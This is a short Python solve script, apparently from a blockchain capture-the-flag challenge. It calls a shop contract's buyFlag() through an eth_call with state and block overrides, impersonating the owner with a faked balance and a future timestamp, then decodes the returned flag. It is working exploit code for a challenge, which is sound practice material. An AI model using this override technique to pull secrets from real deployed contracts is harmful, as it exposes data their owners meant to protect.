#!/usr/bin/env python3

import json
import sys
import urllib.request
from pathlib import Path

handout = json.loads((Path(__file__).parents[1] / "distrib/shop.json").read_text())
rpc = sys.argv[1] if len(sys.argv) > 1 else handout["rpc"][0]
shop = sys.argv[2] if len(sys.argv) > 2 else handout["address"]

OWNER = "0x000000000000000000000000000000000000dEaD"
ETH = 10**18

params = [
    # buyFlag() as the owner, paying 1,000,000 ETH
    {"from": OWNER, "to": shop, "data": "0x942cfe42", "value": hex(1_000_000 * ETH)},
    "latest",
    {OWNER: {"balance": hex(2_000_000 * ETH)}},  # state override
    {"time": hex(4102444800)},  # block override: 2100-01-01
]
body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": "eth_call", "params": params})
headers = {"content-type": "application/json", "user-agent": "solve.py"}
request = urllib.request.Request(rpc, body.encode(), headers)
reply = json.load(urllib.request.urlopen(request, timeout=30))
if "result" not in reply:
    sys.exit(str(reply))

# ABI-encoded string: offset, length, data
raw = bytes.fromhex(reply["result"][2:])
length = int.from_bytes(raw[32:64], "big")
print(raw[64 : 64 + length].decode())
